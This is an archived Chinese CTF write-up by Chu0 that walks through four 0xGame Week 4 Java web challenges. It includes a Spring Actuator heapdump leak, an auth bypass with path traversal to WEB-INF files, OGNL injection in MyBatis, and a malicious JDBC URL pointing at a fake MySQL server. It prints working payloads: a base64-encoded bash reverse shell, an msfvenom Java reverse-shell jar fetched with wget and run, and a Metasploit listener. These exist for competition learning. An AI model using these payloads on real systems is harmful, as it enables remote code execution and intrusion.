---
title: 0xGame WEEK4 java全家桶
author: Chu0
blog_name: 初零·b10g
blog_url: https://bowuchuling.github.io/
source_url: https://bowuchuling.github.io/posts/654uyiuw0.html
published_at: '2023-10-26'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- 笔记
summary: 0xGame gogogo
license: 版权归原作者所有
content_hash: sha256:473efddba9841b3d7d7f37a57e6420da3806df6d764e3c79d82bed839f93ebcc
---

> **原文标题**：0xGame WEEK4 java全家桶
> **作者 / 博客**：Chu0（[初零·b10g](https://bowuchuling.github.io/)）
> **原文链接**：<https://bowuchuling.github.io/posts/654uyiuw0.html>
> **发布日期**：2023-10-26 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## [Week 4] spring

根据提示为springboot的actuator未授权访问漏洞，下载敏感文件heapdump

ctfscript

```mipsasm
java -jar JDumpSpider-1.1-SNAPSHOT-full.jar heapdump
```

![image-20231025213944755](./images/01.webp)

## [Week 4] auth_bypass

绕过姿势：

hackbar：

```awk
//
```

burpsuite：

```awk
/./
```

然后就可以进行任意文件下载了，首先尝试下载敏感文件

```awk
url//download?filename=../WEB-INF/web.xml
```

结果如下

```xml
<?xml version="1.0" encoding="UTF-8"?>
<web-app xmlns="http://xmlns.jcp.org/xml/ns/javaee"
         xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
         xsi:schemaLocation="http://xmlns.jcp.org/xml/ns/javaee http://xmlns.jcp.org/xml/ns/javaee/web-app_4_0.xsd"
         version="4.0">

    <servlet>
        <servlet-name>IndexServlet</servlet-name>
        <servlet-class>com.example.demo.IndexServlet</servlet-class>
    </servlet>
    <servlet>
        <servlet-name>DownloadServlet</servlet-name>
        <servlet-class>com.example.demo.DownloadServlet</servlet-class>
    </servlet>
    <servlet>
        <servlet-name>EvilServlet</servlet-name>
        <servlet-class>com.example.demo.EvilServlet</servlet-class>
    </servlet>

    <servlet-mapping>
        <servlet-name>IndexServlet</servlet-name>
        <url-pattern>/</url-pattern>
    </servlet-mapping>
    <servlet-mapping>
        <servlet-name>DownloadServlet</servlet-name>
        <url-pattern>/download</url-pattern>
    </servlet-mapping>
    <servlet-mapping>
        <servlet-name>EvilServlet</servlet-name>
        <url-pattern>/You_Find_This_Evil_Servlet_a76f02cb8422</url-pattern>
    </servlet-mapping>

    <filter>
        <filter-name>AuthFilter</filter-name>
        <filter-class>com.example.demo.AuthFilter</filter-class>
    </filter>

    <filter-mapping>
        <filter-name>AuthFilter</filter-name>
        <url-pattern>/*</url-pattern>
    </filter-mapping>
</web-app>
```

可以得到一个新的路由，直接访问得到信息有限，根据得到的配置文件尝试源代码的class文件

```awk
/WEB-INF/web.xm1  #WEB应用程序配置文件，描述了servlet和其它应用组件配置及命名规则。
/WEB-INF/classes/  #含站点所有的class文件
/WEB-INF/lib/   #存放WEB应用需要的各种JAR文件
/WEB-INF/src/  #源码目录
WEB-INF/database.properties   #数据库配胃文件
```

```awk
url//download?filename=../WEB-INF/classes/com/example/demo/EvilServlet.class
```

得到源代码之后进行反编译得到路由和执行参数

```gcode
You_Find_This_Evil_Servlet_a76f02cb8422?Evil_Cmd_Arguments_fe37627fed78=ls
```

反弹shell进行rce，命令和平常的不太一样

```dust
bash -c {echo,YmFzaCAtaSA+JiAvZGV2L3RjcC9pcC9wb3J0IDA+JjE=}|{base64,-d}|{bash,-i}
```

![image-20231025221533100](./images/02.webp)

## [Week 4] YourBatis

动态SQL会造成OGNL表达式注入漏洞，测试paylaod如下，传入的时候一定得url编码

```less
@java.lang.Runtime@getRuntime().exec("")
```

这里使用msf得到shell，用下面的命令生成木马文件

```routeros
msfvenom -p java/shell_reverse_tcp LHOST=150.158.24.228 LPORT=250 -f jar > shell.jar
```

将木马下载到靶机上

```elixir
${@java.lang.Runtime@getRuntime().exec("wget http://url/shell.jar -O 2.jar")}
```

在vps上开启msf监听

```routeros
msfconsole
use multi/handler
set PAYLOAD java/shell_reverse_tcp
set LHOST 150.158.24.228
set LPORT 250
run
```

在靶机上执行目标木马，记得url编码

```elixir
${@java.lang.Runtime@getRuntime().exec("java -jar 2.jar")}
```

env得到flag

![image-20231026152548555](./images/03.webp)

## [Week 4] TestConnection

看了hint知道了是jdbc的数据库连接漏洞

利用项目：<https://github.com/fnmsd/MySQL_Fake_Server>

vps启动服务，直接读取环境变量就ok，靶机命令如下

```dts
testConnection?username=&password=&driver=com.mysql.jdbc.Driver&url=jdbc:mysql://110.41.17.183:3306/test?autoDeserialize=true&queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor
```

![image-20231026155354422](./images/04.webp)
